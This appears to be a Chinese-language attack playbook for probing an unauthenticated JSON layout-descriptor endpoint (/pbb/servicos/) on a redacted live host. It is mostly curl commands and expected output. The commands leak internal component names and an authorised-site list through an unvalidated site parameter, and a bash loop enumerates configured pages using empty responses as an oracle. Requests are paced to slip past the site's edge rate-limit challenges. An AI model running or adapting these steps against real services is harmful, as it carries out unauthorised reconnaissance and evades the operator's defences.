# 前置
- 目标 /pbb/servicos/ 页面配置描述符接口（JSON）
- 零认证 / 零 Cookie
- 只读 GET，串行 ≥13s（该站点边缘策略对高频敏感）；本机挂代理时 curl --noproxy '*'

# 1) 基线：读一个已配置页面的布局描述符
curl -sk --noproxy '*' -D - \
  "https://<HOST>/pbb/servicos/?servicodescritor=sim&site=s001&template=t009&pagina=p001"
判据：200 + application/json + Content-Length 约 394
body 含 template.nome 与 areas[].componentes[]，例如：
{"header":true,"breadcrumb":true,"bbBuscaPrincipal":true,"footer":true,
 "template":{"nome":"t009","areas":[{"nome":"TOPO","componentes":["header"]},
 {"nome":"CORPO","componentes":["breadcrumb","bbBuscaPrincipal"]},
 {"nome":"RODAPE","componentes":["footer"]}]}}

# 2) 富描述符：泄露内部组件位名与五区布局
curl -sk --noproxy '*' \
  "https://<HOST>/pbb/servicos/?servicodescritor=sim&site=s001&template=t006&pagina=p002"
判据：200 + 约 860B，body 含
lead / necessidade1P1 / necessidade1P2 / boxConteudo / maisInfo1P6 / maisInfo2 /
callToAction / callToActionForm / relacionados
以及 areas 五区：TOPO / CORPO / FAIXACTA / FAIXA5 / RODAPE

# 3) 访问控制清单泄露：非授权站点返回回退描述符
curl -sk --noproxy '*' \
  "https://<HOST>/pbb/servicos/?servicodescritor=sim&site=s002&template=t009&pagina=p001"
判据：200 + 395B，body 含 "siteAutorizado":["s001"] 与内部模板名 "faixado"
（注意：不存在的站点码 s999 会返回逐字节相同 body → site 不做取值校验）

# 4) 参数行为定标（枚举前必须做，否则结论全错）
- servicodescritor 是死参数：sim/sim2/menu/pagina/layout/idioma/mobile/login/空值/随机值
  全部返回逐字节相同 body（用 md5sum 比对）
- 真正分叉键是 (template,pagina)：
  已配置组合 → 200 + 数百字节 JSON
  未配置组合 → 200 + Content-Length: 0（md5 d41d8cd98f00b204e9800998ecf8427e）

# 5) 枚举已配置页面
for t in t001 t002 t003 t004 t005 t006 t007 t008 t009; do
  for p in p001 p002 p003 p004 p005 p006 p007 p008 p009 p010; do
    sz=$(curl -sk --noproxy '*' -o /tmp/b -w '%{size_download}' \
      "https://<HOST>/pbb/servicos/?servicodescritor=sim&site=s001&template=$t&pagina=$p")
    [ "$sz" -gt 0 ] && echo "$t/$p $sz" && cp /tmp/b "resp_${t}_${p}.json"
    sleep 14
  done
done
→ Content-Length>0 即「已配置页面」；再结合第 2 步的组件位名推断页面结构。

# 失败时的常见原因
- 请求过密 → 边缘挑战/错误页；保持 ≥13s 串行，勿并发
- 把 servicodescritor 当过滤键 → 枚举结果全同，属误判
- 把 200/0B 当「接口不存在」→ 它恰恰是「未配置」的 oracle；必须有第一步的 394B 基线
- 走代理拿到代理页 → --noproxy '*'